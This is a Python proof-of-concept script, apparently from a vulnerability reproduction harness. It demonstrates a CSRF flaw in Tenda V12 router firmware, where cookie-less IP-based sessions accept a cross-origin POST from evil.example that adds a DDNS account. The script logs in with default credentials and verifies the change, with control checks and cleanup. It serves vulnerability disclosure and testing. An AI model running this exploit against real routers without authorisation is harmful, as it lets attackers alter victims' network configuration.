#!/usr/bin/env python3
"""VULN-v12-misc2-csrf - Tenda V12 V56.1.1.11: DSNS state change accepted from a
cross-origin request (no CSRF token / Origin / Referer / Sec-Fetch-Site check).

Root cause (vendor /bin/boa + formSetDDNS handler, unmodified):
  - Boa's authorization is source-IP based: the login list (search_login_list,
    0x410b80) holds the client IP string, no cookie / no token is issued.
    formLogin (0x49eb54) adds the IP, formLogout (0x49fb70) removes it.
  - boa (Boa/0.93.15) never inspects the Origin / Referer / Sec-Fetch-Site
    headers: "Origin" and "Sec-Fetch-Site" do not even appear in the binary,
    and HTTP_REFERER is only exposed to CGI environ, never checked.
  - No handler/form carries any anti-CSRF token; every state-changing URL is
    a plain POST with an application/x-www-form-urlencoded body
    (e.g. ddns.asp: GetSetData.setData("/boaform/formSetDDNS", submitData)).

  Therefore, while the administrator's browser holds a valid (IP-based) session,
  any web page the admin visits can submit a cross-site POST - a simple HTML
  form, no preflight, no cookie needed - to the router's LAN IP and change
  configuration.  Modern browsers add Origin: http://attacker and
  Sec-Fetch-Site: cross-site to such a request; the server ignores them.

  Concrete state change demonstrated: add a DDNS account
      POST /boaform/formSetDDNS
      enable=1&ddnsProv=0&hostname=<attacker host>&username=<attacker user>
        &password=<attacker pass>&select=s0&addacc=1&interface=0
  The handler answers {"errCode":0} and formGetDDNS then lists the account
  (hostname / username / password).  Because the session is IP-bound and
  cookie-less, the cross-origin request is authorised exactly like the admin's
  own page's request.

  Controls:
    - without a login session the identical cross-origin POST -> 302 login
    - after logout the identical cross-origin POST -> 302 login
    - before the trigger the hostname is not in formGetDDNS

What this PoC checks (every request carries X-Repro-Nonce):
  1. control: unauth POST /boaform/formSetDDNS (Origin/Referer forged) -> 302
  2. control: unauth GET  /boaform/formGetDDNS -> 302
  3. login admin/admin (simulate the victim administrator being logged in) -> 3xx
  4. state: GET /boaform/formGetDDNS -> 200, hostname not present yet
  5. trigger: cross-origin POST formSetDDNS (Origin: http://evil.example,
     Referer: http://evil.example/csrf.html, Sec-Fetch-Site: cross-site)
     -> 200 + {"errCode": 0}
  6. verify: GET /boaform/formGetDDNS -> 200, ddnsList contains the hostname
  7. cleanup: POST delacc=1&select=s0 -> 200 and the hostname is gone again
  8. logout, then the identical cross-origin POST -> 302 again

Usage:
    python3 poc/vuln-v12-misc2-csrf.py --target http://127.0.0.1:56956
    REPRO_NONCE=RV-... python3 poc/vuln-v12-misc2-csrf.py --target 127.0.0.1 --port 56956
"""
import argparse
import json
import os
import secrets
import socket
import sys
import traceback

LOGIN_LOC = "/admin/login.asp"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


_TOKEN = None


def token():
    global _TOKEN
    if _TOKEN is None:
        _TOKEN = nonce() or ("LOCAL-" + secrets.token_hex(8))
    return _TOKEN


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(req)
        data = b""
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
    return Resp(data)


def form(host, port, path, pairs, extra_headers=None):
    """application/x-www-form-urlencoded POST, like a browser HTML form / $.post."""
    body = "&".join("%s=%s" % (k, v) for k, v in pairs).encode("latin1")
    hdrs = {"Content-Type": "application/x-www-form-urlencoded"}
    if extra_headers:
        hdrs.update(extra_headers)
    return http_raw(host, port, "POST", path, headers=hdrs, body=body)


def get(host, port, path):
    return http_raw(host, port, "GET", path)


def is_login_redirect(r):
    return r.status == 302 and LOGIN_LOC in r.location


# What a cross-site attacker page (<form> or fetch no-cors) sends
CSRF_HEADERS = {
    "Origin": "http://evil.example",
    "Referer": "http://evil.example/csrf.html",
    "Sec-Fetch-Site": "cross-site",
    "Sec-Fetch-Mode": "no-cors",
    "Sec-Fetch-Dest": "document",
}

DDNS_PATH = "/boaform/formSetDDNS"


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d nonce=%s" % (host, port, nonce() or "<none>"))

    tok = token()
    # per-run hostname so the PoC is re-runnable on the same device
    tag = "".join(c for c in tok.lower() if c.isalnum())[-12:] or secrets.token_hex(4)
    hostname = "csrf-%s.example.com" % tag
    print("token=%s hostname=%s" % (tok, hostname))
    checks = Checks()

    add_pairs = [
        ("enable", "1"), ("ddnsProv", "0"), ("hostname", hostname),
        ("username", "csrfuser"), ("password", "csrfpass"),
        ("email", ""), ("key", ""), ("select", "s0"),
        ("addacc", "1"), ("interface", "0"),
    ]

    # 1. control: no session -> the identical cross-site POST is refused
    r = form(host, port, DDNS_PATH, add_pairs, CSRF_HEADERS)
    checks.add("control: unauth cross-origin POST formSetDDNS -> 302 login",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    # 2. control: no session -> state read is refused too
    r = get(host, port, "/boaform/formGetDDNS")
    checks.add("control: unauth GET formGetDDNS -> 302 login",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    # 3. simulate the victim administrator already logged in (browser session)
    r = form(host, port, "/boaform/admin/formLogin", [
        ("save", "Login"), ("username", "admin"), ("password", "admin"),
        ("timezone", "0"), ("dst_enabled", "0"), ("submit-url", "/admin/login.asp"),
    ])
    checks.add("victim precondition: admin login -> 3xx (IP-based session)",
               r.status in (200, 301, 302),
               "status=%s location=%s" % (r.status, r.location))

    # 4. baseline: logged in, hostname not yet in the DDNS list
    r = get(host, port, "/boaform/formGetDDNS")
    before_ok = (r.status == 200 and hostname.encode() not in r.body)
    checks.add("state: authenticated GET formGetDDNS -> 200, hostname absent before",
               before_ok,
               "status=%s body[:250]=%r" % (r.status, r.text(250)))

    # 5. trigger: cross-origin POST with Origin/Referer/Sec-Fetch-Site from evil
    r = form(host, port, DDNS_PATH, add_pairs, CSRF_HEADERS)
    ok5 = (r.status == 200 and b'"errCode":\t0' in r.body)
    checks.add("trigger: cross-origin POST formSetDDNS -> 200 errCode 0",
               ok5,
               "status=%s body[:160]=%r" % (r.status, r.text(160)))

    # 6. verify: the state change is visible to the authenticated reader
    r = get(host, port, "/boaform/formGetDDNS")
    ok6 = (r.status == 200 and hostname.encode() in r.body and b"csrfuser" in r.body)
    checks.add("verify: GET formGetDDNS lists the cross-origin added account",
               ok6,
               "status=%s body[:350]=%r" % (r.status, r.text(350)))

    # 7. cleanup: delete the entry (delacc) and confirm it is gone
    r = form(host, port, DDNS_PATH, [("delacc", "1"), ("select", "s0")])
    r2 = get(host, port, "/boaform/formGetDDNS")
    ok7 = (r.status == 200 and r2.status == 200 and hostname.encode() not in r2.body)
    checks.add("cleanup: delacc removes the entry again",
               ok7,
               "del status=%s; after body[:200]=%r" % (r.status, r2.text(200)))

    # 8. control: after logout the cross-origin POST is refused again
    r = form(host, port, "/boaform/admin/formLogout", [("save", "Logout")])
    r2 = form(host, port, DDNS_PATH, add_pairs, CSRF_HEADERS)
    checks.add("control: after logout cross-origin POST -> 302 login",
               is_login_redirect(r2),
               "logout status=%s; post status=%s location=%s" % (r.status, r2.status, r2.location))

    ok = checks.all_ok
    if args.json:
        print(json.dumps({"checks": checks.items, "token": tok, "hostname": hostname},
                         ensure_ascii=False, indent=2))
    evidence = (
        "unauth cross-origin POST formSetDDNS -> 302 login; unauth GET formGetDDNS "
        "-> 302 login; admin logged in (IP session) -> 3xx; cross-origin POST "
        "(Origin: http://evil.example, Referer: http://evil.example/csrf.html, "
        "Sec-Fetch-Site: cross-site) formSetDDNS -> 200 errCode 0; GET formGetDDNS "
        "then lists hostname %s / csrfuser; entry removed via delacc; after logout "
        "the same cross-origin POST -> 302 again; token=%s" % (hostname, tok)
    )
    finish("PASS" if ok else "FAIL", evidence)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
